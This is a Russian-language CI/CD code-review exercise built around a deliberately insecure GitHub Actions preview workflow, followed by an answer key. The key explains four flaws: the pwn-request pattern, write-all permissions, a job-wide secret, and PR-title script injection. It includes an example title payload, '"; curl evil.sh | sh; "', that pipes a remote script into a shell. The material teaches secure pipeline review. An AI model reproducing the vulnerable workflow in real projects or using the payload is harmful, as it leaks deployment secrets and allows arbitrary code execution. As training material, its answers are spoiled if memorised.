---
title: "02 · Превью-стенд для pull request"
lang: ru
track: cicd
kind: code-review
doc: task
slug: 02-pull-request-preview
part: 2
tags: [code-review]
versions: "GitHub Actions workflows; actionlint 1.7, PyYAML; nothing is run on GitHub"
status: draft
updated: 2026-12-16
---


# 02 · Превью-стенд для pull request 🟡

🌐 **Русский** · [English](02-pull-request-preview.en.md)

**[Все задачи](overview.ru.md)**

## Контекст PR

Workflow собирает сайт из pull request и выкладывает его на временный стенд `pr-<номер>`. Для выкладки нужен секрет `DEPLOY_TOKEN`.

Требования:

- Превью делается для PR из веток **этого** репозитория (форки вне задачи).
- Код PR (его `npm ci` и скрипты сборки) **не получает секретов**: токен доступен только шагу выкладки.
- Токен `GITHUB_TOKEN` — только чтение.
- Название PR выводится в лог, но не должно исполняться как код.

## Код

`.github/workflows/preview.yml`:

```yaml
name: preview
on:
  pull_request_target:
    types: [opened, synchronize]
permissions: write-all
jobs:
  preview:
    runs-on: ubuntu-latest
    env:
      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo "Preview for ${{ github.event.pull_request.title }}"
      - run: npm ci && npm run build
      - run: ./scripts/deploy-preview.sh "pr-${{ github.event.number }}"
```

## Как проходить

Напиши замечания так, как оставил бы их в PR: строка, что случится, насколько это серьёзно, как исправить. Только после этого открывай разбор.

## Разбор

<details><summary>Сколько здесь проблем</summary>

**4 проблемы:** 2 блокера и 2 важные. Ещё есть одно место, которое выглядит подозрительно, но верно.

</details>

<details><summary>Проблема 1</summary>

**Строка 3 · блокер · `pull_request_target` собирает и запускает код из PR с доступом к секретам**

Событие `pull_request_target` выполняется в контексте базовой ветки: у него есть секреты и токен с записью. Но шаг checkout берёт `head.sha` — код из PR, а `npm ci` и `npm run build` выполняют скрипты из этого кода (`postinstall`, `package.json`, Makefile). Кто угодно, открыв PR, получает `DEPLOY_TOKEN`. Это известная уязвимость «pwn request». Требование — превью только для PR из этого репозитория: используй `pull_request` (у PR из форка секретов нет) и условие по `head.repo.full_name`.

**Комментарий к PR:** «Блокер: `pull_request` вместо `pull_request_target`»

</details>

<details><summary>Проблема 2</summary>

**Строка 5 · важно · `permissions: write-all`**

Токену выданы все права записи: код, пакеты, релизы, issues. Требование — только чтение, а превью-сборке записи не нужно вовсе. Блок `permissions` с `contents: read` ограничивает ущерб, даже если выполнится чужой код.

**Комментарий к PR:** «Задай `permissions: contents: read`»

</details>

<details><summary>Проблема 3</summary>

**Строка 10 · важно · секрет задан на уровне job и виден всем шагам**

Переменная в `env` job попадает в окружение каждого шага, включая `npm ci` и скрипты сборки: любой пакет из зависимостей может её прочитать и отправить наружу. Требование — токен только у шага выкладки: `env` на уровне этого шага.

**Комментарий к PR:** «Перенеси секрет в `env` шага выкладки»

</details>

<details><summary>Проблема 4</summary>

**Строка 15 · блокер · название PR подставляется прямо в текст скрипта**

Выражение `${{ ... }}` вычисляется до запуска оболочки: название `"; curl evil.sh | sh; "` превращается в команды. Автор PR управляет названием, значит, управляет и скриптом. Значение передают через переменную окружения (`env: PR_TITLE: ...`) и используют как `"$PR_TITLE"`: тогда оно остаётся данными. `actionlint` ловит эту ошибку сам.

**Комментарий к PR:** «Передай название через `env`, а не через `${{ }}` в `run`»

</details>

<details><summary>Ловушки: что здесь в порядке</summary>

**Строка 17.** `github.event.number` — целое число, которое подставляет сам GitHub: внедрить в него команду нельзя, так что подстановка прямо в `run` здесь безопасна (и `actionlint` её не отмечает). Опасны только строки, которыми управляет автор: название, ветка, тело PR.

</details>

<details><summary>Замечания вне счёта</summary>

Удалять стенд при закрытии PR стоит отдельным workflow (`pull_request: types: [closed]`); в этой задаче его нет.

</details>

<details><summary>Исправленный код и тесты</summary>

Тесты показывают проблемы на исходном коде и проверяют исправления: [code/fixed/pull-request-preview/.github/workflows/preview.yml](code/fixed/pull-request-preview/.github/workflows/preview.yml), [code/tests/pull-request-preview.bats](code/tests/pull-request-preview.bats).

```bash
cd tracks/cicd/code-review/code
bats tests/pull-request-preview.bats
```

</details>

<details><summary>Связанные материалы</summary>

- [Секреты и окружения](../modules/06-secrets-and-environments/overview.ru.md)
- [Безопасность конвейера](../modules/14-pipeline-security/overview.ru.md)
- [Цепочка поставок](../modules/15-supply-chain/overview.ru.md)

</details>

<details><summary>Источники</summary>

- [GitHub Actions: Secure use reference (script injections)](https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks)
- [GitHub Security Lab: Preventing pwn requests](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/)
- [GitHub Actions: Events that trigger workflows (pull_request_target)](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows#pull_request_target)

</details>
